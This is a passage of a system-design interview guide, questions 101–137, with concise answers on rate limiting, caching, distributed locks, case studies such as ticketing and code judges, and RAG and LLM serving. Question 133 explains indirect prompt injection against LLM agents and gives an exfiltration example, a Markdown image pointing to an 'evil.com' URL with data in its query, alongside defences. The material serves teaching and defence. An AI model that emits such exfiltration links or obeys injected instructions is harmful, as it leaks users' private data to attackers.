Little's Law states $L = \lambda \times W$ (average concurrency = arrival rate × average response time): *at 2,000 req/s and 50 ms latency*, you hold `2,000 × 0.05 = 100` concurrent requests; if latency jumps 10× to 500 ms, concurrency jumps to `1,000`, exhausting threads/connections. By queueing theory, wait time scales roughly with $\frac{\rho}{1 - \rho}$—so pushing utilization $\rho$ from 70% to 95% causes queue latency to spike steeply, leaving zero headroom for a failed AZ or traffic burst. Trade-off: keeping 30–40% headroom costs more idle compute, preventing meltdown under bursts.
*Follow-up:* Why should you size capacity for N+1 (or N+2) availability zones? If one of 3 AZs fails, the remaining 2 AZs instantly absorb `1 / (2/3) = 1.5×` the load—if they were already at 75%, they hit 112.5% and collapse.
Topic: [Capacity Planning](../hld/01_fundamentals/25_capacity_planning/README.md)

---

## 6. HLD Building Blocks (101–110)

**101. How do you implement a Distributed Rate Limiter without race conditions across servers?**
Centralize per-key counters in Redis and execute the read-check-increment logic inside a single atomic **Lua script** (or Redis `INCR` + `EXPIRE` atomically) so two gateway nodes cannot both pass the last token concurrently. Trade-off: one Redis round trip per request adds ~1–2 ms; for ultra-high QPS, batch local token leases (e.g., grab 50 tokens at a time from Redis) accepting slight overshoot across nodes.
*Follow-up:* Should a rate limiter fail open or fail closed if Redis goes down? Fail open for non-security user traffic (with local per-gateway fallback caps) so Redis doesn't become a global outage trigger; fail closed for sensitive login/payment abuse endpoints.
Topic: [Distributed Rate Limiter](../hld/02_building_blocks/01_distributed_rate_limiter/README.md)

**102. Cache-Aside vs. Write-Through vs. Write-Behind—which do you pick and why?**
*Say this first:* My default is cache-aside: read through the cache, and delete the key after a write. The others trade slower writes or possible data loss for a warmer cache.

- **Cache-Aside**: app reads cache → on miss loads DB and populates cache; on write updates DB and **deletes** (not overwrites!) cache key. Resilient to cache failure and caches only requested keys, but suffers cold misses and brief stale races.
- **Write-Through**: writes hit cache + DB synchronously—consistent reads, slower writes, caches cold data.
- **Write-Behind**: writes buffer in cache and flush asynchronously—ultra-fast writes, risks data loss on cache crash.
Trade-off: Cache-Aside with TTL + invalidation is the safest default for most OLTP workloads.
*Follow-up:* Why delete the cache key on DB update instead of updating the cache value directly? Two concurrent updates can finish in opposite orders in DB vs. cache, leaving the cache permanently stuck with the older value until TTL expiry.
Topic: [Distributed Cache](../hld/02_building_blocks/02_distributed_cache/README.md)

**103. A Distributed Lock holder freezes in a GC pause past its lease TTL. How do you prevent data corruption?**
*Say this first:* A lock with a time limit is not enough. Every lock grant gets a higher number, and the storage refuses writes with an older number.

A lease alone is **not** enough: Client A can wake up after Client B acquires the lock and overwrite Client B's data. Issue a strictly monotonic **fencing token** (from etcd/ZooKeeper/DB sequence) with every lock grant, and require the storage layer to reject any write carrying a token older than the highest token it has already seen. Trade-off: requires cooperation from the protected storage resource (conditional update `WHERE version/token < :new_token`).
*Follow-up:* Why is Martin Kleppmann's critique of Redis Redlock important in interviews? Redlock relies on wall-clock timing assumptions across independent Redis nodes and provides no monotonic fencing token, making it fine for efficiency locks (avoiding duplicate work) but unsafe for strict correctness locks.
Topic: [Distributed Lock](../hld/02_building_blocks/03_distributed_lock/README.md)

**104. Snowflake IDs vs. UUIDv4 vs. UUIDv7 as database primary keys?**
**UUIDv4** is 128-bit random—zero coordination, but random inserts fragment B-Tree index pages and thrash buffer pools. **Snowflake** (64-bit: timestamp + worker ID + sequence) is compact, time-sortable, and B-Tree friendly, but needs worker-ID assignment and clock-rollback protection. **UUIDv7** (RFC 9562) puts a 48-bit Unix millisecond timestamp first + random bits—time-ordered B-Tree locality with zero coordination, at 16 bytes instead of 8. Trade-off: Snowflake saves 8 bytes/index entry; UUIDv7 removes operational worker-ID coordination.
*Follow-up:* What should a Snowflake generator do if NTP steps the system clock backward by 50 ms? Refuse/wait briefly until the clock catches up to `last_ts` (or fail loudly on large jumps) rather than emitting duplicate IDs.
Topic: [Unique ID Generator](../hld/02_building_blocks/04_unique_id_generator/README.md)

**105. In a distributed Message Queue (Kafka vs. SQS), when does partition ordering break and how do you handle poison pills?**
*Say this first:* Order holds only inside one partition. A message that always fails goes to a dead letter queue after a few tries, so the rest can move on.

Kafka guarantees order **within a single partition** (e.g., partition by `order_id`), never across partitions—and retrying a failed message later breaks per-key order unless you pause that partition or use a retry topic. For a **poison pill** (malformed payload that crashes every consumer), cap retries (e.g., 5 attempts) and route it to a **Dead-Letter Queue (DLQ)** with alerts so healthy messages keep flowing. Trade-off: Kafka gives replayable logs and high throughput; SQS gives per-message visibility timeouts and effortless independent consumer scaling.
*Follow-up:* Why can't you scale Kafka consumers beyond the number of partitions in a topic? Because each partition is assigned to at most one consumer within a consumer group—extra consumers sit idle.
Topic: [Message Queue](../hld/02_building_blocks/05_message_queue/README.md)

**106. What belongs in an API Gateway—and what must stay OUT of it?**
Put cross-cutting edge concerns in the gateway: TLS termination, JWT/API-key auth, rate limiting, request size caps, routing, CORS, and access logging. Keep **domain business logic, multi-service orchestration, and heavy DB queries** out of the gateway so it stays fast, stateless, and doesn't become a deployment bottleneck for every product team. Trade-off: centralizing edge policy gives uniform security, while making the gateway a tier-0 single hop that must run redundant across AZs.
*Follow-up:* What is the Backend-for-Frontend (BFF) pattern? Separate thin aggregation gateways for web, mobile, and partner clients so mobile gets compact payloads without complicating the core API gateway.
Topic: [API Gateway](../hld/02_building_blocks/06_api_gateway/README.md)

**107. How does an Inverted Search Index (Elasticsearch/OpenSearch) work, and why is near-real-time search eventually consistent?**
*Say this first:* It stores, for each word, the documents that contain it. New documents become searchable at the next refresh, about one second later by default.

Documents are tokenized (lowercasing, stemming) into an inverted map `term → sorted posting list of (doc_id, positions)` scored with **BM25** (term frequency with saturation + inverse document frequency + length normalization). Writes land in an in-memory buffer that a **refresh** (every 1 s by default) turns into immutable Lucene segments (merged in the background), making newly written docs searchable after ~1 s rather than instantaneously. Trade-off: immutable segments make concurrent reads lock-free and fast, at the cost of refresh lag and merge I/O.
*Follow-up:* Why shouldn't you use Elasticsearch as your primary system of record? It lacks full multi-document ACID transactions and is optimized for search; keep authoritative state in SQL/NoSQL and stream updates to the search index via CDC/outbox.
Topic: [Search Index](../hld/02_building_blocks/07_search_index/README.md)

**108. How do you upload and serve 5 GB videos or backups efficiently with Object Storage + CDN?**
*Say this first:* The file never passes through my servers. The client uploads parts directly to storage with signed links, and downloads come from a CDN.

Never stream 5 GB through your app servers! Have the API return **presigned multipart upload URLs** so clients upload chunks directly to S3/GCS in parallel with resume support; on completion, verify checksums and serve downloads through a **CDN** with immutable content-addressed or versioned URLs (`v2/file.mp4`) so you never need slow global cache purges. Trade-off: presigned URLs offload bandwidth completely, requiring short expiry times, and a check of real size and type after the upload (a size limit inside the signature is only possible with a presigned POST policy, not with multipart).
*Follow-up:* What is an **Origin Shield** in a CDN? An extra intermediate cache tier between regional edge PoPs and your origin so 100 edge PoPs missing the same viral object trigger only 1 fetch to S3/origin instead of 100.
Topic: [Object Storage & CDN](../hld/02_building_blocks/08_object_storage_and_cdn/README.md)

**109. When do you use Pull vs. Push consumption between a broker and workers?**
**Pull** (Kafka, SQS) lets each worker fetch only as many messages as it has capacity to process—giving natural backpressure and easy batching. **Push** (webhooks, pub/sub push) lowers idle polling and simplifies tiny consumers, but risks overwhelming slow consumers without flow-control windows. Trade-off: Pull prevents overload storms at the cost of slightly more client polling logic.
*Follow-up:* How does long polling fix the waste of naive pull loops? The broker holds the poll request open for up to e.g. 20 s until a message arrives, combining pull backpressure with near-instant delivery and zero empty-poll churn.
Topic: [Message Queue](../hld/02_building_blocks/05_message_queue/README.md)

**110. How do you handle cache penetration (attackers querying millions of non-existent IDs)?**
Every miss bypasses Redis and hits the primary DB. Defend with two layers: (1) cache negative results (`NULL` sentinel with a short TTL like *30–60 s*), and/or (2) place a compact **Bloom Filter** (or request-ID format validator) in front of the DB so nonexistent IDs are rejected in RAM. Trade-off: negative caching delays visibility if that ID is legitimately created seconds later (invalidate on create!).
*Follow-up:* How is cache penetration different from cache avalanche? Penetration hits *non-existent* keys repeatedly; avalanche is when thousands of *valid* keys expire simultaneously or a cache cluster fails (fix with TTL jitter + circuit breakers).
Topic: [Distributed Cache](../hld/02_building_blocks/02_distributed_cache/README.md)

---

## 7. HLD Case Studies (111–130)

**111. News Feed: fan-out-on-write (push) vs. fan-out-on-read (pull)—why use a hybrid?**
Push pre-computes followers' feeds on post (fast $O(1)$ reads), but a celebrity with 50M followers creates a 50M-write storm on every post. Pull merges followed authors at read time (cheap writes), but slows reads for users following 1,000 accounts. Hybrid pushes for normal users and pulls + merges only the few celebrities a user follows at read time. Trade-off: extra merge logic on read eliminates celebrity write storms while keeping reads fast.
*Follow-up:* What happens when a user unfollows someone or an author deletes a post? Remove/filter deleted post IDs at read time (or asynchronously prune feed lists) so deletes take effect immediately without scanning millions of timelines synchronously.
Topic: [News Feed](../hld/03_case_studies/11_news_feed/design.md)

**112. URL Shortener: HTTP `301` vs. `302` redirect—what is the trade-off?**
`301 Moved Permanently` lets browsers and CDNs cache the redirect—slashing origin read load and redirect latency, but hiding future click analytics and making target URL edits slow to propagate. `302 Found` (or `307`) sends every click through your server so analytics and link updates work accurately, at higher server load. Trade-off: pick `301` for immutable high-volume links; pick `302` when click tracking or editable destinations matter.
*Follow-up:* How do you generate unique 7-character Base62 short codes without collisions at 100M links/day? Allocate disjoint numeric ranges from a coordinator (or Snowflake/KGS pre-generated pool) and Base62-encode each unique integer—zero collision checks needed (`62^7 ≈ 3.5 trillion` codes).
Topic: [TinyURL](../hld/03_case_studies/01_tinyurl/design.md)

**113. Flash Sale vs. Event Ticket Booking: how do you survive a 500k-user T=0 spike with zero overselling?**
*Say this first:* Let people in slowly through a waiting room, and make "check stock and reduce it" one atomic step.

Absorb the thundering herd at the edge using a **virtual waiting room** issuing short-lived signed `admission_token`s at a paced rate (e.g., *2,000/s*). For fungible flash-sale items, decrement stock atomically (`UPDATE ... WHERE stock >= qty` or Redis Lua + async order queue); for chosen stadium seats, lock rows in sorted `seat_id` order (`ORDER BY seat_id FOR UPDATE`), hold with TTL, and freeze expiry (`PAYMENT_PENDING`) before calling the PSP. Trade-off: waiting rooms add a few seconds of queue UX in exchange for keeping checkout fast and consistent.
*Follow-up:* Why serve the stadium seat map from a 1–2 s stale cache instead of querying PostgreSQL? Serving 2,000 full-venue scans/s from the primary would starve hold writes; a 1-second stale map only causes an occasional clean `409 Conflict` when two buyers click the same seat.
Topic: [Event Ticket Booking](../hld/03_case_studies/21_ticket_booking/design.md)

**114. Chat (WhatsApp): how do you guarantee message order, delivery receipts, and offline sync?**
Assign a monotonic `seq_id` per conversation from a single partition/owner, and let clients attach a client-generated `client_msg_id` for idempotent retries. Persist the message to the conversation store *before* ACKing the sender (`sent`), push over WebSocket if online (or wake via APNs/FCM push if offline), and let reconnecting devices fetch missed ranges by `last_seq_id`. Trade-off: per-conversation sequencing gives exact chat order without needing global clock sync.
*Follow-up:* How do you scale a 500-person group chat differently from a 100k-viewer live broadcast? A 500-person group fans out durably per member inbox; a 100k+ live broadcast uses a hierarchical pub/sub tree + adaptive sampling without storing 100k inbox copies.
Topic: [WhatsApp Chat](../hld/03_case_studies/03_whatsapp/design.md)

**115. Uber / Proximity Service: why use Geohash, S2, or H3 instead of `WHERE lat BETWEEN ... AND lon BETWEEN ...`?**
*Say this first:* A normal index is good at one dimension, and location has two. A grid turns a place into one cell id that can be indexed.

2D lat/lon range queries scan poorly on single-column B-Trees and distort near the poles. Spatial grids (Geohash, Google S2, Uber H3) map 2D locations into 1D cell IDs so nearby places usually share a prefix. Two places on opposite sides of a cell border may not, so also check the neighbouring cells (8 for a square grid, 6 for hexagons). Trade-off: **H3 hexagons** have uniform center-to-neighbor distances (no diagonal corner skew like squares), while **S2/Geohash** give clean hierarchical containment.
*Follow-up:* Why keep active driver locations in memory (Redis/RAM) instead of updating PostgreSQL every 4 seconds? Millions of drivers × 1 update every 4 s = hundreds of thousands of ephemeral writes/s that don't need disk durability—only trip state transitions need ACID SQL.
Topic: [Uber](../hld/03_case_studies/02_uber/design.md)

**116. YouTube / Netflix: how does Adaptive Bitrate Streaming (HLS/DASH) work?**
After upload, a DAG transcoding pipeline splits the video into short *2–6 s* segments and encodes each segment at multiple resolutions/bitrates (360p, 720p, 1080p, 4K) stored in object storage and cached at CDN edges. The player downloads a manifest and switches quality seamlessly at segment boundaries based on measured throughput and buffer health. Trade-off: encoding multiple renditions multiplies storage and compute upfront, eliminating stalls across fluctuating mobile and fiber networks.
*Follow-up:* Why transcode only popular videos into expensive codecs like AV1 while keeping long-tail uploads in H.264? Because a small top fraction of videos accounts for most egress bandwidth—AV1's heavy encoding cost pays off only when amortized over high view counts.
Topic: [YouTube / Netflix](../hld/03_case_studies/04_youtube_netflix/design.md)

**117. How does Kafka achieve huge throughput—and what does `acks=all` + `min.insync.replicas` guarantee?**
Kafka writes sequentially to append-only partition log segments, relies on the OS page cache, batches messages, and uses **zero-copy (`sendfile`)** to transfer bytes directly from page cache to NIC without copying into user space. Setting `acks=all` with `replication.factor=3` and `min.insync.replicas=2` guarantees every *committed* message survives 1 broker loss without data loss (never uncommitted messages!). Trade-off: `acks=all` adds follower replication RTT and rejects writes if fewer than 2 replicas are in-sync.
*Follow-up:* What happens if you enable `unclean.leader.election.enable=true`? An out-of-sync follower can become leader if all ISR nodes fail—restoring availability at the cost of permanently losing committed messages!
Topic: [Kafka Internals](../hld/03_case_studies/05_kafka/design.md)

**118. Payment Gateway: why use a double-entry ledger, and how do you reconcile external bank settlements?**
A single mutable `balance` column hides history and cannot prove where money went. A **double-entry ledger** records immutable balanced debit/credit entries summing to zero for every transaction (recomputed/checked against cached balances). Because external PSPs and card networks settle asynchronously (T+1/T+2), run automated daily **three-way reconciliation** comparing internal ledger, PSP webhooks, and bank settlement files, flagging any mismatch for investigation. Trade-off: extra ledger rows and reconciliation jobs in exchange for auditability and zero silent penny loss.
*Follow-up:* What if a merchant sends the same charge request twice during a network retry? Deduplicate using `(merchant_id, idempotency_key)` stored in the same ACID transaction as the payment intent row, returning the original status without re-charging.
Topic: [Payment Gateway](../hld/03_case_studies/06_payment_gateway/design.md)

**119. Google Docs: Operational Transformation (OT) vs. CRDTs for real-time collaborative editing?**
*Say this first:* OT needs a server that decides the order. CRDTs can merge in any order, which suits offline work, but they carry more metadata.

**OT** transforms incoming operations against concurrent operations on a central server (compact ops, well-understood undo, requires a central authority to sequence). **CRDTs** assign unique globally ordered IDs to every character/operation so replicas merge in *any* order mathematically (great for offline-first and P2P sync, at the cost of higher metadata/tombstone memory overhead). Trade-off: OT simplifies memory when a central server already exists; CRDTs shine when offline edits and multi-master sync are first-class.
*Follow-up:* Why can't a global collaborative editor promise "< 50 ms sync worldwide"? Light in fibre covers about 200,000 km/s, so New York to Tokyo (*about 10,850 km*) takes at least 54 ms one way, and real cables are longer—local edits render in < 10 ms optimistically while remote sync takes network RTT.
Topic: [Google Docs](../hld/03_case_studies/08_google_docs/design.md)

**120. Web Crawler: how do you enforce politeness and avoid infinite spider traps?**
Separate the **URL frontier** into priority queues (importance) mapped to per-host back queues so at most one worker hits a given domain at a time, honouring `robots.txt` and per-host crawl delays. Prevent infinite traps (dynamic calendars, session IDs) by normalizing URLs, capping URL length/path depth and max pages per domain, and deduplicating both URLs (Bloom filter / RocksDB) and near-duplicate page content (**SimHash**). Trade-off: strict politeness throttles crawl speed per large site to avoid getting IP-banned or DDoSing hosts.
*Follow-up:* Why cache DNS lookups locally inside the crawler cluster? Standard synchronous DNS resolution takes tens of milliseconds per host and becomes a major throughput bottleneck across millions of domains.
Topic: [Web Crawler](../hld/03_case_studies/09_web_crawler/design.md)

**121. Monitoring System (Datadog): why do Time-Series Databases (TSDBs) explode on high-cardinality tags?**
A TSDB indexes every unique `(metric_name, label_set)` combination as a distinct time series. Adding `user_id` or `request_id` as a metric tag creates millions of short-lived series, blowing up inverted-index RAM and compaction CPU. Keep metric tags low-cardinality (`service`, `region`, `status_code`), compress timestamps/values with delta-of-delta + XOR encoding (Gorilla), and downsample old data into rollups (10 s → 1 min → 1 hour). Trade-off: rollups lose fine second-level spikes after retention windows in exchange for far fewer stored points (10 s → 1 hour is 360 times fewer).
*Follow-up:* Pull (Prometheus) vs. Push (StatsD/agent) metric collection? Pull simplifies target discovery and avoids flood storms; Push works better for short-lived serverless/batch jobs and firewalled NAT nodes.
Topic: [Monitoring / Datadog](../hld/03_case_studies/10_monitoring_datadog/design.md)

**122. Typeahead / Autocomplete: how do you serve sub-50 ms top-10 suggestions for 100k QPS?**
Build an in-memory **Trie** (or FST) where every prefix node pre-caches its **top-K** weighted completions, turning prefix lookup into $O(\text{prefix\_len})$ with zero subtree traversal at query time. Shard by prefix ranges (e.g., `a–c`, `d–g`, splitting hot prefixes like `"how "`), debounce keystrokes on the client (*100–150 ms*), and rebuild/swap Trie snapshots asynchronously from sampled search logs rather than mutating the live Trie on every search. Trade-off: suggestions lag trending queries by minutes while keeping read latency tiny and lock-free.
*Follow-up:* How do you stop an offensive or newly trending spam query from appearing in autocomplete? Run a fast blocklist filter at both offline Trie build time and query serving time for immediate emergency removal.
Topic: [Typeahead](../hld/03_case_studies/12_typeahead/design.md)

**123. File Storage (Dropbox): why chunk files into 4 MB blocks instead of uploading whole files?**
*Say this first:* Changing a small part should not upload the whole file. Chunks also allow resuming, and equal chunks are stored once.

Splitting files into content-addressed *~4 MB* chunks (`SHA-256` hash) gives **delta sync** (changing a few bytes in place uploads only the changed chunk; inserting bytes shifts every later fixed-size chunk, which content-defined chunking avoids), **deduplication** across copies/versions, and resumable parallel transfers. Keep metadata (folder hierarchy, chunk lists, version vectors) in a strongly consistent sharded SQL DB and immutable chunk blobs in object storage. Trade-off: chunking adds metadata overhead and requires reference-counted/delayed GC for deleted blocks.
*Follow-up:* What happens when two offline laptops edit the same document and reconnect? Detect the conflicting parent version via optimistic concurrency (`expected_version`) and save the second edit as a "conflicted copy" so neither user's work is silently overwritten.
Topic: [Dropbox File Storage](../hld/03_case_studies/15_file_storage_dropbox/design.md)

**124. Distributed Job Scheduler: how do you survive top-of-the-hour (`0 * * * *`) cron spikes and prevent duplicate runs?**
*Say this first:* Load jobs a few seconds early, and let a unique key on (job, planned time) make sure each run is created only once.

Partition `jobs` across shards with one active poller per shard, **pre-fetch** due jobs *5–10 s* early into a task queue/delay buffer, enforce `UNIQUE (shard_id, job_id, scheduled_at)` on `job_runs` (so dual-poller overlap cannot create two runs for one slot), and guard worker execution with leases + monotonic `fencing_token`s. Always compute `next_run_at` in the job's IANA timezone (never `+ 86400 s` across DST!) and define explicit `misfire_policy` (`FIRE_ONCE`, `SKIP`, `CATCH_UP`). Trade-off: pre-fetching smooths DB spikes, requiring workers to hold runs until exact `scheduled_at`.
*Follow-up:* What if the database creates a `job_runs` row and the poller crashes before enqueuing to Kafka? A periodic DB sweeper picks up `PENDING` rows older than e.g. 15 s and re-enqueues them (outbox pattern).
Topic: [Distributed Job Scheduler](../hld/03_case_studies/16_job_scheduler/design.md)

**125. Stock Exchange Matching Engine: why is it single-threaded per symbol, and how does it stay durable without touching disk per order?**
A single-threaded in-memory event loop per symbol shard (using price-time priority order books) eliminates lock contention and guarantees **100% deterministic replay** at microsecond latency. Durability comes from replicating the sequenced inbound order log to hot standby replicas via an append-only journal (or consensus ring) so a crashed primary fails over to an identical deterministic state in milliseconds. Trade-off: single-threaded shards scale horizontally across symbols, not within a single mega-symbol.
*Follow-up:* Why use integer ticks instead of floats for order prices? Floating-point rounding errors would break exact price-level dictionary keys and violate regulatory accounting rules.
Topic: [Stock Exchange](../hld/03_case_studies/20_stock_exchange/design.md)

**126. Hotel Reservation System: why track fungible `(hotel_id, room_type_id, stay_date)` counts instead of assigning physical room numbers at booking?**
*Say this first:* Guests book a room *type*, not a room. Count free rooms per type and night, and choose the room number at check-in.

Assigning physical rooms at booking fragments inventory (Room 101 free Mon–Wed + Room 102 free Wed–Fri falsely rejects a Mon–Fri stay even though a King room is free every night). Tracking per-night counts sharded by `hotel_id` lets one single-shard ACID transaction lock all stay nights in `stay_date ASC` order (preventing deadlocks), supports controlled `overbook_limit`, and leaves room-number assignment to check-in. Trade-off: physical room upgrades/walks must be handled at the front desk when no-shows are lower than predicted.
*Follow-up:* How do you handle a 200:1 search-to-book ratio? Serve geo/filter searches from OpenSearch + Redis availability cache updated via transactional outbox/Kafka (~1 s stale OK), and enforce strict inventory caps only in PostgreSQL at booking time.
Topic: [Hotel Reservation](../hld/03_case_studies/22_hotel_reservation/design.md)

**127. Video Conferencing (Zoom / Meet): P2P Mesh vs. SFU vs. MCU—and how do you scale a 1,000-person call?**
*Say this first:* Use an SFU: each person uploads once and the server forwards the streams without decoding them. For 1,000 people, connect SFUs in several regions.

P2P Mesh ($N - 1$ uplinks) collapses past 3–4 users; MCUs decode/mix/re-encode everything (huge CPU/GPU cost + latency, reserved for cloud recording or legacy SIP); **SFUs** forward media packets without decoding the video, using **Simulcast/SVC** + RTCP TWCC feedback to send each viewer the right bitrate layer while protecting Opus audio first. For 1,000 participants globally, **cascade regional SFUs** over a private backbone and forward only active speakers + visible gallery tiles. Trade-off: SFUs are NIC-bandwidth bound and require a new peer connection (new DTLS handshake, not just ICE restart) when failing over to a backup SFU.
*Follow-up:* How do participants behind strict corporate firewalls that block all UDP still join? ICE automatically falls back to **TURN over TCP/TLS on port 443**, mimicking HTTPS traffic at slightly higher relay cost and jitter.
Topic: [Video Conferencing](../hld/03_case_studies/23_video_conferencing/design.md)

**128. Online Code Judge (LeetCode): why aren't plain Docker containers safe for untrusted submissions?**
*Say this first:* Containers share the kernel with the host, so one kernel bug is enough to escape. Give each run a small virtual machine and strict limits.

Plain containers share the host Linux kernel, so one kernel syscall CVE lets hostile code escape to the host or read hidden test suites. Use **defense in depth**: ephemeral **Firecracker microVMs** (separate guest kernel from pre-warmed snapshots) or gVisor + Linux namespaces (zero external network) + **seccomp-bpf** + **cgroups v2** (`memory.max`, `swap=0`, `pids.max`, pinned dedicated CPU core), compile inside a separate resource-capped sandbox, and enforce both CPU time and wall-clock kill limits (`sleep()` protection). Trade-off: dedicated pinned cores and microVMs cost more per host, guaranteeing security and deterministic `AC`/`TLE` verdicts.
*Follow-up:* How do you survive a ~24× submission burst during a weekly 100k-user contest? Pre-warm dedicated judge nodes 15 min before the known start time, isolate `contest` / `practice` / `custom-run` priority queues, and cache the ~100 GB test corpus on local worker NVMe SSDs.
Topic: [Online Code Judge](../hld/03_case_studies/24_online_code_judge/design.md)

**129. Live Video Comments (1M concurrent viewers): how do you prevent a 1,000-comment/s storm from melting egress?**
*Say this first:* Nobody can read 1,000 comments a second. Send each viewer a small sample in batches, through layers of servers.

Naive broadcast of `1,000 comments/s × 200 B × 1M viewers = 200 GB/s (1.6 Tbps)` is unsustainable and unreadable. Use a **two-tier fan-out tree** (Aggregator → Regional Brokers → Edge SSE Gateways holding ~100k connections each) plus **priority-preserving adaptive sampling and 1 s batching** (always keep creator/mod/paid messages, sample general chat to ~10 comments/s = 2 KB/s per viewer → `16 Gbps`, a **100× reduction**), while echoing the author's own comment immediately in their `POST` `201` response. Trade-off: general viewers see a curated live sample during mega-storms while every author still sees their own message.
*Follow-up:* How do you stop live chat from spoiling a sports goal 8 seconds before the HLS video plays it? Stamp each comment with `stream_offset_ms` so the player buffers comments until `player_offset_ms >= comment.stream_offset_ms` (and reuse the same offset for VOD replay).
Topic: [Live Video Comments](../hld/03_case_studies/25_live_comments/design.md)

**130. Maps (Google Maps) vs. Email Service (Gmail): name the single hardest systems invariant in each.**
*Say this first:* Maps: update traffic without rebuilding all routes. Email: once you have said "accepted", never lose the message.

- **Google Maps**: updating live traffic every minute across 500M road segments without rebuilding the whole routing index → **Customizable Route Planning (CRP)** separates slow metric-independent graph partitioning from fast parallel per-cell cost customization, fed by HMM map-matched median driver speeds.
- **Email (SMTP, RFC 5321)**: never losing an accepted message → return `250` after `DATA` **only after** durably persisting body + replicated queue job, deduplicate retries via `UNIQUE (user_id, delivery_key)`, retry `4xx`/timeouts (RFC 5321 advises ≥ 30 min intervals, 4–5 days give-up) with `5xx` permanent stop, and authenticate senders via SPF, DKIM, and DMARC (RFC 9989).
Trade-off: Maps drops/samples raw GPS batches freely to protect latency; Email accepts rare duplicates on network timeouts rather than ever losing an accepted message.
*Follow-up:* Why do passing SPF, DKIM, and DMARC still not stop spam? They only prove *which domain* sent the message and that it wasn't altered—spammers can register and authenticate their own domains, so reputation and content classifiers are still required.
Topic: [Email Service](../hld/03_case_studies/27_email_service/design.md) · [Google Maps](../hld/03_case_studies/26_google_maps/design.md)

---

## 8. AI / ML Systems & LLD (131–150)

**131. Walk through a production RAG pipeline from ingest to grounded answer.**
**Ingest**: parse → structure-aware chunking (with document/section headers) → embed + BM25 index alongside `tenant_id`/ACL metadata. **Query**: hybrid retrieval (vector + BM25 merged via RRF) with in-graph ACL filtering → live permission check → cross-encoder rerank top *50 → 5* → assemble prompt with citation IDs → generate → verify citations and output schema. Trade-off: hybrid + reranking adds *50–150 ms* latency in exchange for sharply higher retrieval precision and fewer hallucinations.
*Follow-up:* When should you skip RAG and put the whole document directly in the prompt? When the corpus is small and static enough to fit comfortably in context with **prompt caching**, avoiding chunking boundary losses.
Topic: [RAG Platform](../ai_ml/hld/01_rag_platform/design.md)

**132. Why must you evaluate RAG retrieval and generation separately—and how do you debias an LLM judge?**
*Say this first:* If the answer is wrong, I need to know which half failed: finding the text or using it. So each half has its own test set and metrics.

Split **retrieval** (Recall@k, MRR on labeled `(query, gold_doc_ids)`) from **generation** (faithfulness to context + answer relevance) so you know whether to fix chunking/search or the prompt/model. For **LLM-as-a-Judge** (Zheng et al., 2023), counter **position bias** (swap `(A, B)` and `(B, A)`), **verbosity bias** (binary pass/fail rubrics checking facts first), and **self-enhancement bias** (judge with a different model family), and calibrate against 100–300 human labels via Cohen's $\kappa$. Trade-off: calibrated judges scale CI evals cheaply, while still needing human audits for high-risk domains.
*Follow-up:* Why is PR-AUC better than ROC-AUC for a 0.5% fraud detector? With 99.5% negatives, even a 1% false-positive rate produces 995 false alarms vs. 450 caught (~31% precision); ROC-AUC hides that collapse while PR-AUC exposes it directly.
Topic: [Evaluating ML & LLM Systems](../ai_ml/hld/00_fundamentals/evaluation.md)

**133. Explain indirect prompt injection and the "three-factor" security rule for LLM agents.**
*Say this first:* Text the model reads can contain commands. The worst case needs three things together: private data, untrusted text and a way to send data out. Remove one.

Because LLMs mix instructions and untrusted data in one token stream, hidden text inside an email, web page, or tool result can hijack the model's next tool call. Severe breaches happen when one session combines **private data**, **untrusted content**, and an **exfiltration channel** (external send, HTTP tool, or rendered Markdown `![](https://evil.com/?...)`). Enforce least-privilege user-scoped credentials, strict argument validation, human approval showing exact arguments on writes, and CSP/image blocking in deterministic code—never in the prompt alone. Trade-off: approvals add UX friction, preventing silent data theft.
*Follow-up:* What is the "confused deputy" attack in an enterprise agent? The agent executes tools using a broad shared service account instead of the calling user's own OAuth/RBAC scope, letting a low-privilege user trick it into reading admin data.
Topic: [LLM Application Security](../ai_ml/hld/00_fundamentals/llm_security.md)

**134. What is training-serving skew, and how does a Feature Store prevent it?**
Skew happens when online serving computes a feature slightly differently from offline training (different SQL vs. Python null handling, timezone bugs, or future-data leakage from naive joins). A Feature Store pairs one shared feature definition with **point-in-time (`AS OF`) joins** offline and low-latency key-value lookup online (or you log exact served feature vectors at inference time and train on those logs). Trade-off: training on logged serving features eliminates skew automatically, but cannot backfill brand-new features for historical dates.
*Follow-up:* How do you detect model degradation when ground-truth fraud labels take 30–60 days to arrive? Monitor feature schema/null spikes, input PSI/KS drift, predicted score percentile shifts, and fast business proxies (manual review rates, disputes).
Topic: [MLOps & Monitoring](../ai_ml/hld/00_fundamentals/mlops_and_monitoring.md)

**135. How do you roll out a new ML model or prompt version safely in production?**
Version model weights, prompt template, retriever config, and data snapshot together in a registry → pass offline golden + adversarial regression gates → run sampled **shadow traffic** (with write side effects disabled!) to check latency/errors/deltas → **canary** (*1% → 5%*) with automated guardrail rollback → A/B ramp, keeping the prior version warm for instant pointer rollback. Trade-off: shadow + canary adds temporary compute cost, catching silent regressions before 100% of users see them.
*Follow-up:* Why shouldn't you auto-promote a nightly retrained model without gates? One upstream ETL bug filling a feature with zeros will train and promote a broken model automatically.
Topic: [MLOps & Monitoring](../ai_ml/hld/00_fundamentals/mlops_and_monitoring.md)

**136. Why does an LLM Token Rate Limiter reserve tokens *before* calling the model, then settle afterward?**
Output length is unknown until generation finishes, so checking usage only *after* the call allows 50 concurrent requests to burst far past a tenant's TPM budget. Reserve `input_tokens + max_output_tokens` atomically upfront under the rate limiter, run the LLM outside the lock, and refund the unused difference `(max_output_tokens - actual_output_tokens)` on completion (or on failure). Trade-off: pessimistic reservation can temporarily throttle parallel requests near the ceiling when `max_output_tokens` is set overly high.
*Follow-up:* What should happen if the caller omits `max_output_tokens`? Enforce a sane per-tier server default ceiling so one request cannot reserve the tenant's entire minute budget.
Topic: [Token Rate Limiter](../ai_ml/lld/12_token_rate_limiter/README.md)

**137. What actually bottlenecks LLM inference serving, and how do Continuous Batching + PagedAttention help?**
*Say this first:* Reading the prompt is limited by compute, and writing the answer by memory. Continuous batching fills free places after every token.

**Prefill** is compute-bound (sets TTFT); **decode** is memory-bandwidth and **KV-cache** bound (every token reads all model weights and grows the KV cache). Static batching wastes GPU cycles waiting for the longest sequence in a batch; **continuous (iteration-level) batching** inserts new requests and evicts finished ones at every token step. **PagedAttention** splits KV caches into fixed-size virtual pages, eliminating contiguous-memory fragmentation and raising concurrent batch size. Trade-off: continuous batching complicates scheduling (long prefills can stall active decodes unless chunked or disaggregated).
